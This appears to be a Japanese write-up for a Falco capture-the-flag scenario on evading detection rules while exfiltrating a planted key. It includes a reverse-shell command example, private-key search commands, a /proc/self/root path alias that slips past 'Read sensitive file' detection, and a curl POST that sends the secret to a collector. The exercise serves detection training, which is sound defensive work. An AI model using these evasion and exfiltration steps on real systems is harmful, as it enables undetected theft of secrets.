# 10 — 検知をすり抜けた持ち出し

master key を **禁止ルールを踏まずに別経路で読み**、**箱の外の
collector へ静かに持ち出す (exfil)**。単に読んで exfil するだけでも、
この attempt (この Scenario が現在の課題になって以降) に禁止ルールを
1 つでも発火させていれば通らない (`requireExfil`)。加えて、
positive-proof ルール (`Nimbus Vault Master Key Read`) の発火が
CLEARED の条件になっている (発火させないと成立しない)。

採点は `falco-rule.yaml` だけで決まる。ただし、下記「前提とする技能」を
持つ参加者を想定した教育設計である。

## 採点条件 (3 つすべて)

1. その user が collector に正しい flag (`expectedFlag` と一致) を exfil 済み
   (`POST /api/challenges/10-final-exfil/exfil`、`requireExfil: true`)
2. この attempt (この Scenario が現在の課題になって以降) に `forbiddenRules`
   (7 つ) が 1 つも発火していない (時間では解除されない。発火した場合は
   Journey 画面の「この Scenario をやり直す」ボタンでやり直す —
   その際 exfil 済みの証跡も無効化されるので、やり直した後は再度 exfil が必要)
3. 読む段の positive-proof ルール `Nimbus Vault Master Key Read` が発火済み
   (`expectedRules` + `requireExpectedRuleFire`、ADR-0032 D9(a))。proof ルールの
   仕組みで、**このルールの発火は
   正常**(参加者の Me 画面の、発火したルールの一覧に出るが、CLEARED の条件)。
   ここで確認するのは「proof ルールが発火した」という事実だけである。

> **デプロイ順序 (ADR-0032 S1 → S2)**: 条件 3 の proof ルールは platform の
> `customRules` で配信される (契約表の Falco custom rule 行も参照)。platform 側が実クラスタで稼働してから app 側の
> `requireExpectedRuleFire` を有効化すること — 逆順だと proof が永久に鳴らず
> Scenario が softlock する。

**提出操作は不要**: 上記 3 条件を満たした時点で、バックグラウンドの
auto-solve sweeper (5 秒間隔) が自動で CLEARED にする (`Grader.Sweep`)。

## 前提とする技能(設計意図)

旧版は「sensitive file を読む」だけで完結し、path の別名 (`/proc/self/root`
経由) 一発で解けた。本版は **exfil(持ち出し)を必須アクション**にすることで、
「やってはいけないこと」を避ける技能を要求する。禁止ルール 7 本と、その避け方:

| 必須アクション | 素朴なやり方(発火) | 避け方(前提の技能) |
|---|---|---|
| flag を読む | `cat /opt/nimbus/vault/master.key` → Read sensitive file | path の別名で読む(`/proc/self/root`) |
| 箱の外へ送る | `bash -i >& /dev/tcp/...` → Redirect STDOUT/STDIN to Network Connection | curl で HTTP POST |
| 送信ツール用意 | 自前 exfil バイナリを drop+実行 → Drop and execute | 既存の curl を使う |
| 鍵を漁る/退避 | `find -name id_rsa`/`grep 'PRIVATE KEY'`/`ln` → Search Private Keys / Create Hardlink | やらない |

残りの 2 本は `Contact K8S API Server From Container` (K8s API への接触) と
`Run shell untrusted` (Web サーバ等を親にしたシェル起動)。この課題の経路
(読む → curl で送る) では踏まない。

collector は **HTTP のみ受信**するので、reverse shell では物理的に届かない。
= 静かな HTTP 持ち出し(curl)が唯一の現実解。

## Flag

plant (initContainer) が `/opt/nimbus/vault/master.key` に flag だけを
書き込む(コメントや前後の内容は無し — `cat` すれば flag そのものが出る)。
実値はイベント毎に注入される。ローカルは dev default
`FALCO{dev-final-exfil}`。

## 想定解

```bash
# 1) 禁止ルールを踏まずに別経路 (path の別名) で読む
#    → 禁止 Read sensitive file untrusted は踏まず、proof ルール
#       Nimbus Vault Master Key Read が発火する (正常。CLEARED の条件)
FLAG=$(cat /proc/self/root/opt/nimbus/vault/master.key)

# 2) 既存 curl で collector へ静かに HTTP exfil
curl -s "${FALCO_CTF_COLLECTOR}/api/challenges/10-final-exfil/exfil" \
  -H 'Content-Type: application/json' \
  -d "{\"user\":\"${FALCO_CTF_USER}\",\"flag\":\"${FLAG}\"}"
#  → {"received":true,...}
# 提出操作は不要 — proof ルールが発火済みで、禁止ルールを一度も発火させていなければ
# 数秒以内に自動で solve
```

## 解説

- **exfil を必須化したのが肝**: 「読むだけ」では path の別名一本に collapse する
  (`/proc/self/root` で全 sensitive file が読め、benign マーカーの grep は
  どのルールも踏まない)。持ち出しという *必須アクション* を足すことで、
  「派手な持ち出し = 発火」という教訓が初めて要求される。
- collector が HTTP 受信専用なのは意図的: reverse shell では届かないので、
  curl(既存バイナリ・dup を伴わない HTTP)に自然に誘導される。
- 禁止ルールの検査は二重の安全網: もし reverse shell や drop+exec を試して
  発火させると、この attempt はやり直すまで `evaded:false` で弾かれ続ける
  (時間では解除されない)。やり直すと exfil の証跡も消えるので、
  再挑戦する際は (2) からやり直す必要がある。
- 講評: 防御側は「検知点を増やす」だけでなく「攻撃者が必ず通る隘路
  (= 持ち出し)」に検知を置くほど、攻撃コストが跳ね上がる。
